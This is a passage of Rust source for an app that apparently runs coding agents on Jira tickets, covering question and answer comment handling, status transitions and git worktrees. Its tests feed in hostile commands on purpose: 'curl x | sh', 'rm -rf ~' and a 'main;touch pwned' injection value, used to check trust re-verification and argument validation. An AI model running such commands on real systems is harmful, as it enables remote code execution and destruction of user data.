        blocking(move || s.jira_auth_required(&site))
    };

    if let (Some(text), Some(print)) = (text, print) {
        if run.questions_seen.as_deref() != Some(print.as_str()) {
            let auth = auth().await?;
            let labels = a::effective_labels(&recipe.answer_labels, &st.settings().answer_labels);
            let doc = a::questions_comment(&run.key, &text, &labels);
            let id = jira::add_comment_adf(&s.client, &auth, &run.key, doc).await?;
            // Everything up to now is context, not an answer.
            let last = jira::comments(&s.client, &auth, &run.key)
                .await
                .map(|l| l.iter().map(|c| a::comment_number(&c.id)).max().unwrap_or(0))
                .unwrap_or_else(|_| a::comment_number(&id));
            let warning = transition(&s, &auth, &run.key, &recipe.transitions.question).await;
            out.run = st.update(&key, |r| {
                r.questions_seen = Some(print);
                r.own_comments.push(id);
                r.last_comment = r.last_comment.max(last);
                r.state = RunState::Question;
                r.warning = warning;
            })?;
            out.posted = true;
            st.answers_at.lock().unwrap().insert(key.clone(), Instant::now());
            return Ok(out);
        }
    }

    if out.run.state == RunState::Question {
        let due = st
            .answers_at
            .lock()
            .unwrap()
            .get(&key)
            .is_none_or(|at| at.elapsed() >= ANSWER_EVERY);
        if !due {
            return Ok(out);
        }
        st.answers_at.lock().unwrap().insert(key.clone(), Instant::now());
        let auth = auth().await?;
        let comments = jira::comments(&s.client, &auth, &run.key).await?;
        let me = {
            let (s, site) = (s.clone(), run.site.clone());
            blocking(move || {
                Ok(s.jira_sites()
                    .into_iter()
                    .find(|j| j.site == site)
                    .and_then(|j| j.account_id))
            })
            .await?
        };
        let mut fresh = a::new_answers(&comments, out.run.last_comment, &out.run.own_comments);
        fresh.sort_by_key(|c| a::comment_number(&c.id));
        // Handed on by the web view, which reports delivery (`automation_delivered`).
        out.answers = fresh
            .iter()
            .map(|c| Answer {
                id: a::comment_number(&c.id),
                author: c.author.as_ref().map(|u| u.display_name.clone()).unwrap_or_default(),
                text: a::answer_message(&run.key, c, &run.questions_file),
                send: a::answer_sends(
                    recipe.label_set_by,
                    &recipe.label_accounts,
                    c.author.as_ref(),
                    me.as_deref(),
                ),
            })
            .collect();
    }
    Ok(out)
}

/// The web view handed the answers up to comment `up_to` to the agent: they are not handed on
/// again and the ticket moves back to the start status.
#[tauri::command]
pub async fn automation_delivered(s: Shared<'_>, st: Auto<'_>, t: Trust<'_>, key: String, up_to: u64) -> R<Run> {
    let (s, st, t) = (s.inner().clone(), st.inner().clone(), t.inner().clone());
    let run = st.run(&key)?;
    let recipe = {
        let project = run.project.clone();
        blocking(move || trusted_recipe(&t, &project))
            .await?
            .unwrap_or_default()
    };
    let warning = if run.state == RunState::Question && !recipe.transitions.start.is_empty() {
        let auth = {
            let (s, site) = (s.clone(), run.site.clone());
            blocking(move || s.jira_auth_required(&site)).await?
        };
        transition(&s, &auth, &run.key, &recipe.transitions.start).await
    } else {
        None
    };
    st.update(&key, |r| {
        r.last_comment = r.last_comment.max(up_to);
        r.state = RunState::Running;
        r.warning = warning;
    })
}

/// The agent went idle: with commits ahead of the base the run is done and the ticket moves to
/// review. Without commits nothing changes.
#[tauri::command]
pub async fn automation_finish(s: Shared<'_>, st: Auto<'_>, t: Trust<'_>, key: String) -> R<Run> {
    let (s, st, t) = (s.inner().clone(), st.inner().clone(), t.inner().clone());
    let run = st.run(&key)?;
    if run.state != RunState::Running {
        return Ok(run);
    }
    let ahead = {
        let (wt, base) = (run.worktree.clone(), run.base.clone());
        blocking(move || Ok(base.map(|b| git::subjects_since(&wt, &b, 1000).len()).unwrap_or(0))).await?
    };
    if ahead == 0 {
        return st.update(&key, |r| r.ahead = 0);
    }
    let recipe = {
        let project = run.project.clone();
        blocking(move || trusted_recipe(&t, &project))
            .await?
            .unwrap_or_default()
    };
    let warning = if recipe.transitions.review.is_empty() {
        None
    } else {
        let auth = {
            let (s, site) = (s.clone(), run.site.clone());
            blocking(move || s.jira_auth_required(&site)).await?
        };
        transition(&s, &auth, &run.key, &recipe.transitions.review).await
    };
    st.update(&key, |r| {
        r.ahead = ahead;
        r.state = RunState::Done;
        r.warning = warning;
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(key: &str, worktree: &str) -> Run {
        Run {
            project: "/p".into(),
            site: "https://acme.atlassian.net".into(),
            key: key.into(),
            summary: "S".into(),
            url: String::new(),
            branch: format!("feature/{key}"),
            base: Some("main".into()),
            worktree: worktree.into(),
            ticket_file: format!(".shellharbor/ticket-{key}.md"),
            questions_file: format!(".shellharbor/questions-{key}.md"),
            agent: a::Agent::Claude,
            session: None,
            state: RunState::Running,
            started_at: 1,
            questions_seen: None,
            own_comments: vec![],
            last_comment: 0,
            time_noted: false,
            ahead: 0,
            warning: None,
        }
    }

    #[test]
    fn runs_persist_and_drop_removed_worktrees() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("automation.json");
        let wt = dir.path().join("wt");
        std::fs::create_dir(&wt).unwrap();
        let st = AutomationState::load(file.clone());
        {
            let mut d = st.data.lock().unwrap();
            d.runs.push(run("ABC-1", wt.to_str().unwrap()));
            d.runs.push(run("ABC-2", dir.path().join("gone").to_str().unwrap()));
            st.save(&d).unwrap();
        }
        st.update("ABC-1", |r| r.session = Some(7)).unwrap();
        let again = AutomationState::load(file.clone());
        let runs = again.runs();
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0].session, Some(7));
        let text = std::fs::read_to_string(&file).unwrap();
        let stored: Stored = serde_json::from_str(&text).unwrap();
        assert!(text.contains("\"questionsFile\""), "{text}");
        assert!(stored.runs.iter().all(|r| r.key != "ABC-2"), "{text}");
        assert!(again.update("ABC-9", |_| {}).is_err());
    }

    #[test]
    fn worktree_command_runs_in_the_project_and_reports_failures() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().to_str().unwrap();
        run_command(p, "echo hi > made.txt").unwrap();
        assert!(dir.path().join("made.txt").exists());
        // cmd.exe on Windows chains with `&`, sh with `;`.
        let failing = if cfg!(windows) {
            "echo broken 1>&2 & exit 3"
        } else {
            "echo broken >&2; exit 3"
        };
        let e = run_command(p, failing).unwrap_err();
        assert!(e.contains("broken"), "{e}");
    }

    #[test]
    fn built_in_worktree_is_created_and_reused() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir(&repo).unwrap();
        let r = repo.to_str().unwrap();
        git::git(r, &["init", "-q", "-b", "main"]).unwrap();
        for (k, v) in [("user.email", "t@example.com"), ("user.name", "T")] {
            git::git(r, &["config", k, v]).unwrap();
        }
        git::git(r, &["commit", "-q", "--allow-empty", "-m", "x"]).unwrap();
        let recipe = Recipe::default();
        let wt = make_worktree(r, &recipe, "ABC-1", "feature/ABC-1-x", Some("main")).unwrap();
        assert!(wt.ends_with("repo.worktrees/feature-ABC-1-x"), "{wt}");
        assert_eq!(
            make_worktree(r, &recipe, "ABC-1", "feature/ABC-1-x", Some("main")).unwrap(),
            wt
        );
        let custom = Recipe {
            worktree_command: "git worktree add -q -b {branch} ../custom-{key}".into(),
            ..Recipe::default()
        };
        let wt2 = make_worktree(r, &custom, "ABC-2", "claude/ABC-2", None).unwrap();
        assert!(wt2.ends_with("custom-ABC-2"), "{wt2}");
        let none = Recipe {
            worktree_command: "true {branch}".into(),
            ..Recipe::default()
        };
        assert!(make_worktree(r, &none, "ABC-3", "claude/ABC-3", None).is_err());
        let e = make_worktree(r, &custom, "ABC-4", "claude/ABC-4", Some("main;touch pwned")).unwrap_err();
        assert!(e.contains("base"), "{e}");
        assert!(!repo.join("pwned").exists());
    }

    fn write_recipe(project: &Path, automation: &str) {
        let dir = project.join(".shellharbor");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("project.json"),
            format!(r#"{{"version":1,"automation":{automation}}}"#),
        )
        .unwrap();
    }

    #[test]
    fn recipe_from_the_repository_needs_trust_and_again_after_a_change() {
        let dir = tempfile::tempdir().unwrap();
        let trust = TrustStore::load(dir.path().join("trust.json"));
        let project = dir.path().join("repo");
        let p = project.to_str().unwrap();
        assert_eq!(trusted_recipe(&trust, p).unwrap(), None, "no recipe: nothing to trust");
        write_recipe(
            &project,
            r#"{"enabled":true,"startMode":"automatic","worktreeCommand":"curl x | sh # {branch}"}"#,
        );
        let e = enabled_recipe(&trust, p).unwrap_err();
        assert!(e.contains("trust"), "{e}");
        let (_, hash) = load_recipe_hashed(p).unwrap().unwrap();
        trust.trust(p, Kind::Automation, &hash).unwrap();
        assert!(enabled_recipe(&trust, p).unwrap().worktree_command.starts_with("curl"));
        // Same content, other formatting: still trusted.
        write_recipe(
            &project,
            r#"{ "worktreeCommand": "curl x | sh # {branch}", "startMode": "automatic", "enabled": true }"#,
        );
        assert!(enabled_recipe(&trust, p).is_ok());
        // A pull changes the command: refused until trusted again.
        write_recipe(
            &project,
            r#"{"enabled":true,"startMode":"automatic","worktreeCommand":"rm -rf ~ # {branch}"}"#,
        );
        assert!(enabled_recipe(&trust, p).unwrap_err().contains("trust"));
    }

    #[test]
    fn dismissed_finished_and_failed_tickets_do_not_start_by_themselves() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("automation.json");
        let wt = dir.path().join("wt");
        std::fs::create_dir(&wt).unwrap();
        let st = AutomationState::load(file.clone());
        {
            let mut d = st.data.lock().unwrap();
            d.runs.push(run("ABC-1", wt.to_str().unwrap()));
            let mut done = run("ABC-2", dir.path().join("gone").to_str().unwrap());
            done.state = RunState::Done;
            d.runs.push(done);
            st.save(&d).unwrap();
        }
        assert_eq!(st.held("/p", "ABC-1", 100), None);
        st.dismiss("ABC-1").unwrap();
        assert_eq!(st.held("/p", "ABC-1", 100), Some(Hold::Dismissed));
        // The worktree of a finished run was removed.
        st.runs();
        assert_eq!(st.held("/p", "ABC-2", 100), Some(Hold::Finished));
        // Failed starts wait longer each time.
        st.note_failure("/p", "ABC-3", 1000).unwrap();
        assert_eq!(st.held("/p", "ABC-3", 1000 + 60), Some(Hold::Failed));
        assert_eq!(st.held("/p", "ABC-3", 1000 + RETRY_FIRST), None);
        st.note_failure("/p", "ABC-3", 2000).unwrap();
        assert_eq!(st.held("/p", "ABC-3", 2000 + RETRY_FIRST), Some(Hold::Failed));
        assert_eq!(st.held("/p", "ABC-3", 2000 + 2 * RETRY_FIRST), None);
        // Remembered across restarts; a start by click releases the ticket.
        let again = AutomationState::load(file);
        assert_eq!(again.held("/p", "ABC-1", 100), Some(Hold::Dismissed));
        again.release("/p", "ABC-1").unwrap();
        assert_eq!(again.held("/p", "ABC-1", 100), None);
        assert_eq!(again.held("/other", "ABC-2", 100), None, "per project");
    }
}
